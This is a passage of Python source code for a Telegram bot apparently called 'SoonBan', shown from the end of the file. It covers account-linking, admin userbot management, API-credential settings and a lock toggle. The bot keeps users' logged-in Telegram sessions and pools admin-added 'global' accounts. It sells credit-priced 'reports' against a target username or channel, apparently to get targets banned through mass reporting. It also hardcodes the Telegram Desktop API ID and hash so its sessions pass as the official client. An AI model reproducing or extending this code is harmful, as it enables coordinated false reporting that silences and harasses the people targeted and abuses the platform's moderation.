    await send_log(f"📱 <b>ACCOUNT LINKED</b>: <code>{uid}</code> → <code>{phone}</code>")

    if after_login == "admin_global":
        # Admin added a global userbot account
        db2    = get_db()
        g_accs = db2["settings"].get("userbot_accounts", [])
        await bot.send_message(
            uid,
            f"✅ <b>{sc('GLOBAL USERBOT ACCOUNT ADDED!')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"📱  <b>{sc('Phone')}</b>          »  <code>{phone}</code>\n"
            f"🌐  <b>{sc('Total global accs')}</b>  »  <code>{len(g_accs)}</code>\n\n"
            f"<i>{sc('Ab yeh account sab premium users ke reports mein use hoga.')}</i>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"📋 {sc('List Accounts')}", callback_data="adm_list_userbot", style="primary")],
                [Btn(text=f"🏠 {sc('Admin Panel')}",  callback_data="nav_admin",         style="primary")],
            ]),
        )
        await send_log(f"🌐 <b>GLOBAL USERBOT ADDED</b>: <code>{phone}</code> by admin <code>{uid}</code>")
    elif after_login == "mass_report":
        # came from report flow — link done, now redirect to target entry
        db2  = get_db()
        user = get_user(db2, uid)
        cpr  = db2["settings"]["credits_per_report"]
        await bot.send_message(
            uid,
            f"✅ <b>{sc('YOUR ID HAS BEEN LOGGED IN!')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"📱  <b>{sc('Account')}</b>  »  <code>{phone}</code>\n"
            f"💳  <b>{sc('Credits')}</b>  »  <code>{user['credits']}</code>\n"
            f"💀  <b>{sc('Reports left')}</b>  »  <code>{user['credits'] // cpr if cpr else '∞'}</code>\n\n"
            f"─────────────────────────\n"
            f"🎯 <b>{sc('Ab target bhejo:')}</b>\n"
            f"<code>@username</code>  ·  <code>username</code>  ·  <code>123456789</code>  ·  <code>-100123456789</code>\n\n"
            f"⭐ <b>{sc('@username se best results milte hain')}</b> ✅",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"➕ {sc('Add More Account')}", callback_data="nav_link_account", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
            ]),
        )
        # set FSM so next text message is treated as the report target
        await state.set_state(ReportState.waiting_username)
    else:
        # normal link-account flow (from banning panel "Link My Account" button)
        db2  = get_db()
        total_linked = len(_get_linked_sessions(uid, db2))
        await bot.send_message(
            uid,
            f"✅ <b>{sc('Account linked successfully!')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"📱  <b>{sc('Phone')}</b>        »  <code>{phone}</code>\n"
            f"🔢  <b>{sc('Total accounts')}</b>  »  <code>{total_linked}</code>\n\n"
            f"<i>{sc('Bot kabhi logout nahi karega. Reporting ke liye Banning Panel use karo.')}</i>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"➕ {sc('Add More Account')}", callback_data="nav_link_account", style="primary")],
                [Btn(text=f"☠️ {sc('Start Reporting')}", callback_data="nav_report", style="danger")],
                [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
            ]),
        )


# ── Unlink account ──────────────────────────────────────────────────────────
@dp.callback_query(F.data == "nav_unlink_account")
async def nav_unlink_account(cb: CallbackQuery):
    await safe_answer(cb)
    uid = cb.from_user.id
    db  = get_db()
    sessions_list = _get_linked_sessions(uid, db)
    if not sessions_list:
        await safe_edit(cb, f"ℹ️ {sc('Koi linked account nahi hai.')}", back_kb()); return

    rows = [
        [Btn(text=f"🗑 {s.get('phone', '?')} remove", callback_data=f"unlink_{i}", style="danger")]
        for i, s in enumerate(sessions_list)
    ]
    rows.append([Btn(text=f"🏠 {sc('Back')}", callback_data="nav_link_account", style="primary")])
    await safe_edit(cb,
        f"🗑 <b>{sc('REMOVE LINKED ACCOUNT')}</b>\n\n{sc('Kaun sa remove karna hai?')}",
        InlineKeyboardMarkup(inline_keyboard=rows)
    )


@dp.callback_query(F.data.startswith("unlink_"))
async def do_unlink_account(cb: CallbackQuery):
    await safe_answer(cb)
    uid = cb.from_user.id
    idx = int(cb.data.split("_", 1)[1])
    db  = get_db()
    sessions_list = _get_linked_sessions(uid, db)
    if 0 <= idx < len(sessions_list):
        removed = sessions_list.pop(idx)
        save_db(db)
        await safe_edit(cb,
            f"✅ {sc('Account removed:')} <code>{removed.get('phone', '?')}</code>",
            back_kb()
        )
    else:
        await safe_edit(cb, f"❌ {sc('Invalid index.')}", back_kb())


# ══════════════════════════════════════════════════════════════
#  ADMIN — USERBOT ACCOUNT MANAGEMENT
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_add_userbot")
async def adm_add_userbot_start(cb: CallbackQuery, state: FSMContext):
    """Admin se global userbot account add karo via phone login."""
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS: return

    if not PYROGRAM_OK:
        await safe_edit(cb,
            f"❌ <b>{sc('Pyrogram not installed')}</b>\n"
            f"<code>pip install pyrogram tgcrypto</code>",
            back_kb()); return

    await safe_edit(cb,
        f"📱 <b>{sc('ADD GLOBAL USERBOT ACCOUNT')}</b>\n\n"
        f"{sc('Phone number bhejo (international format):')}\n<code>+91XXXXXXXXXX</code>",
        back_kb()
    )
    # Mark this login as admin-global so _save_userbot_session routes to userbot_accounts
    await state.update_data(after_login="admin_global")
    await state.set_state(UserbotState.phone)


@dp.callback_query(F.data == "adm_list_userbot")
async def adm_list_userbot(cb: CallbackQuery):
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS: return
    db   = get_db()
    accs = db["settings"].get("userbot_accounts", [])
    if not accs:
        await safe_edit(cb, f"ℹ️ {sc('Koi global userbot account nahi hai.')}", back_kb()); return

    lines = "\n".join(
        f"  {i+1}. <code>{a.get('phone', '?')}</code>"
        for i, a in enumerate(accs)
    )
    rows = [
        [Btn(text=f"🗑 Remove {a.get('phone','?')}", callback_data=f"adm_ubot_del_{i}", style="danger")]
        for i, a in enumerate(accs)
    ]
    rows.append([Btn(text=f"🏠 {sc('Back')}", callback_data="nav_admin", style="primary")])
    await safe_edit(cb,
        f"📋 <b>{sc('GLOBAL USERBOT ACCOUNTS')}</b>\n\n{lines}",
        InlineKeyboardMarkup(inline_keyboard=rows)
    )


@dp.callback_query(F.data.startswith("adm_ubot_del_"))
async def adm_delete_userbot(cb: CallbackQuery):
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS: return
    idx  = int(cb.data.split("_")[-1])
    db   = get_db()
    accs = db["settings"].setdefault("userbot_accounts", [])
    if 0 <= idx < len(accs):
        removed = accs.pop(idx)
        save_db(db)
        await safe_edit(cb, f"✅ {sc('Removed:')} <code>{removed.get('phone', '?')}</code>", back_kb())
    else:
        await safe_edit(cb, f"❌ {sc('Invalid.')}", back_kb())



# ══════════════════════════════════════════════════════════════
#  ADMIN — PYROGRAM API CREDENTIALS (stored in DB)
# ══════════════════════════════════════════════════════════════

class PyroApiState(StatesGroup):
    api_id   = State()
    api_hash = State()


@dp.callback_query(F.data == "adm_pyro_api")
async def adm_pyro_api_menu(cb: CallbackQuery, state: FSMContext):
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS: return
    db   = get_db()
    s    = db.get("settings", {})
    c_aid   = int(s.get("pyro_api_id", 0))
    c_ahash = s.get("pyro_api_hash", "")
    if c_aid and c_ahash:
        status  = "✅ Custom (admin-set)"
        show_id   = c_aid
        show_hash = c_ahash
    else:
        status  = "✅ Built-in (Telegram Desktop) — works without setup"
        show_id   = 2040
        show_hash = "b18441a1ff607e10a989891a5462e627"
    await safe_edit(cb,
        f"⚙️ <b>{sc('PYROGRAM API CREDENTIALS')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"<b>API ID:</b>   <code>{show_id}</code>\n"
        f"<b>API Hash:</b> <code>{show_hash}</code>\n"
        f"<b>Status:</b>  {status}\n\n"
        f"<i>{sc('Custom set karna ho toh my.telegram.org se lo. Warna kuch karne ki zaroorat nahi.')}</i>",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"✏️ {sc('Set Custom API ID + Hash')}", callback_data="adm_set_pyro_creds", style="primary")],
            [Btn(text=f"🏠 {sc('Back')}", callback_data="nav_admin", style="primary")],
        ])
    )


@dp.callback_query(F.data == "adm_set_pyro_creds")
async def adm_set_pyro_start(cb: CallbackQuery, state: FSMContext):
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS: return
    await safe_edit(cb,
        f"⚙️ <b>{sc('SET API ID')}</b>\n\n"
        f"{sc('my.telegram.org → API Development Tools → App api_id bhejo:')}",
        back_kb()
    )
    await state.set_state(PyroApiState.api_id)


@dp.message(PyroApiState.api_id)
async def adm_got_api_id(msg: Message, state: FSMContext):
    if msg.from_user.id not in ADMIN_IDS: return
    try:
        val = int(msg.text.strip())
    except ValueError:
        await msg.answer(f"❌ {sc('Sirf number bhejo (e.g. 12345678).')}"); return
    await state.update_data(api_id=val)
    await state.set_state(PyroApiState.api_hash)
    await msg.answer(
        f"✅ API ID: <code>{val}</code>\n\n"
        f"⚙️ <b>{sc('Ab API HASH bhejo:')}</b>\n"
        f"<i>{sc('my.telegram.org pe same page pe milega.')}</i>",
        parse_mode="HTML"
    )


@dp.message(PyroApiState.api_hash)
async def adm_got_api_hash(msg: Message, state: FSMContext):
    if msg.from_user.id not in ADMIN_IDS: return
    h = msg.text.strip()
    if len(h) < 10:
        await msg.answer(f"❌ {sc('Valid API hash bhejo.')}"); return
    data = await state.get_data()
    api_id = data.get("api_id", 0)

    db = get_db()
    db["settings"]["pyro_api_id"]   = api_id
    db["settings"]["pyro_api_hash"] = h
    save_db(db)
    await state.clear()

    await msg.answer(
        f"✅ <b>{sc('Pyrogram API credentials saved!')}</b>\n\n"
        f"<b>API ID:</b>   <code>{api_id}</code>\n"
        f"<b>API Hash:</b> <code>{h}</code>",
        parse_mode="HTML",
        reply_markup=back_kb()
    )
    await send_log(f"⚙️ <b>PYRO API SET</b> by <code>{msg.from_user.id}</code>")



# ══════════════════════════════════════════════════════════════
#  BOT LOCK / UNLOCK  (admin only)
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_toggle_lock")
async def adm_toggle_lock(cb: CallbackQuery):
    await safe_answer(cb)
    if cb.from_user.id not in ADMIN_IDS:
        return
    db  = get_db()
    cur = db["settings"].get("bot_locked", False)
    db["settings"]["bot_locked"] = not cur
    save_db(db)
    new_state = db["settings"]["bot_locked"]
    icon  = "🔒" if new_state else "🔓"
    label = sc("LOCKED") if new_state else sc("UNLOCKED")
    await safe_edit(cb,
        f"{icon} <b>{sc('BOT IS NOW')} {label}</b>\n\n"
        f"<i>{sc('Normal users can') + (sc(' NOT') if new_state else '') + sc(' access the bot.')}</i>",
        back_kb()
    )
    await send_log(f"{icon} <b>BOT {'LOCKED' if new_state else 'UNLOCKED'}</b> by <code>{cb.from_user.id}</code>")


def webapp_menu_kb() -> InlineKeyboardMarkup:
    from aiogram.types import WebAppInfo
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn(text=f"🌐 {sc('Open App')}", web_app=WebAppInfo(url=WEBAPP_URL), style="primary")],
        [
            Btn(text=f"☠️ {sc('Report')}",  callback_data="nav_report", style="danger"),
            Btn(text=f"📊 {sc('Status')}",  callback_data="nav_status", style="primary"),
        ],
        [
            Btn(text=f"💳 {sc('Credits')}", callback_data="nav_credits", style="success"),
            Btn(text=f"👥 {sc('Refer')}",   callback_data="nav_refer", style="primary"),
        ],
        [
            Btn(text=f"⏹ {sc('Stop')}",    callback_data="nav_stop", style="danger"),
            Btn(text=f"❓ {sc('Help')}",    callback_data="nav_help", style="primary"),
        ],
    ])


@dp.message(Command("app"))
async def cmd_app(msg: Message):
    from aiogram.types import WebAppInfo
    await msg.answer(
        f"🌐 <b>{sc('SoonBan Web App')}</b>\n\n{sc('Colored UI, live stats, admin panel — sab kuch.')}",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🌐 {sc('Open App')}", web_app=WebAppInfo(url=WEBAPP_URL), style="primary")]
        ])
    )

@dp.callback_query()
async def catch_all_callbacks(cb: CallbackQuery):
    """Catch-all: answer any unhandled/stale callback so buttons don't freeze."""
    try:
        await cb.answer()
    except Exception:
        pass


if __name__ == "__main__":
    asyncio.run(main())

